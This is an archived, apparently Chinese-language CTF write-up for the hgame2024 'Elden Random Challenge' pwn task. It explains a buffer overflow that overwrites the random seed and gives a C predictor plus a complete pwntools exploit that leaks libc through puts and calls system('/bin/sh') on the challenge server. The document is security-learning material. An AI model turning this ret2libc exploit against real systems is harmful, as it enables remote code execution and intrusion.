---
title: hgame2024 week1 - Elden Random Challenge
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/02/06/W1_EldenRandomChallenge
published_at: '2024-02-06'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- buffer overflow
- result predicting
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:0d99bf9622c2d6e95610df369473d36a4f7cc4f1366ac11eeff5bfb5b18e01e5
---

> **原文标题**：hgame2024 week1 - Elden Random Challenge
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/02/06/W1_EldenRandomChallenge>
> **发布日期**：2024-02-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x64 |
| RELRO | Partial |
| Canary | off |
| NX | on |
| PIE | off |
| strip | no |

## 解题思路

`buf`是10字节，但读入18字节，因此可以溢出到`seed`，以此控制random的结果，如改为0。
编写c程序，模拟99次应该输入的数据，接着打ret2libc即可

## EXPLOIT

```iseeu
// randint.c
#include <stdio.h>
#include <stdlib.h>

int main(void) {
    srand(0);
    for (int i = 0; i < 99; i++) {
        int randint = rand() % 100 + 1;
        printf("%d\n", randint);
    }
    return 0;
}
```

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']

def payload(lo:int):
    global sh
    if lo:
        sh = process('./random')
        libc = ELF('/usr/lib/libc.so.6')
        if lo & 2:
            gdb.attach(sh)
    else:
        sh = remote('47.100.137.175', 31193)
        libc = ELF('./libc.so.6')
    elf = ELF('./random')
    putsPlt = elf.plt['puts']
    putsGot = elf.got['puts']
    popRdiAddr = 0x401423
    myreadAddr = elf.symbols['myread']

    probe = process('./randint')
    nums = []
    for i in range(99):
        nums.append(probe.recvline(False))
    probe.close()

    sh.send(b'RocketDev\0' + p64(0)) # write seed to 0
    for i in range(99):
        sh.recvuntil(b'ber:')
        sh.send(p64(int(nums[i])))
    sh.recvuntil(b'mind.\n')

    # payload 1, leak libc
    sh.sendline(b'0'*0x38 + p64(popRdiAddr) + p64(putsGot) + p64(putsPlt) + p64(myreadAddr))

    putsGotAddr = u64(sh.recvline()[:6] + b'\0\0')
    libcBase = putsGotAddr - libc.symbols['puts']
    shstrAddr = libcBase + next(libc.search(b'/bin/sh'))
    systemAddr = libcBase + libc.symbols['system']
    retAddr = 0x401286
    sleep(0.5)

    # payload 2, invoke system
    sh.sendline(b'0'*0x38 + p64(popRdiAddr) + p64(shstrAddr) + p64(retAddr) + p64(systemAddr))

    sh.interactive()
```
